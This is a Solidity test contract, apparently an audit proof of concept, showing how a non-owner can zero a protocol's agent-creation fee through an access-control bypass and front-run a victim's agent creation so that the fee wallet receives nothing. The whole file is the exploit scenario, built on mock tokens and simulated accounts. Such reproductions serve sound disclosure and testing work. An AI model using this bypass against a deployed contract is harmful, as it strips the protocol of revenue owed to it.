// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9002_L02_r2 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        // Watch the fee-collection wallet: this is where protocol revenue lands.
        _protocol(FEE_WALLET);

        // Admin registers payment token and sets a non-zero creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol for normal use.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker front-runs the victim's creation by zeroing the cost.
        bytes memory data = abi.encodeWithSignature(
            "setCreateAgentTokenCost(address,uint256)", address(mockToken), uint256(0)
        );
        bool ok = _bypass("nonOwnerSetsCreateAgentCost", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Victim's in-flight creation now executes against zero cost.
        bytes32 pid = keccak256("victim-project");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));

        // Harmful outcome: fee collection wallet received nothing (revenue lost).
        assertEq(mockToken.balanceOf(FEE_WALLET), 0, "fee was collected");
        _impact("lost_fee", 100e18);
    }
}
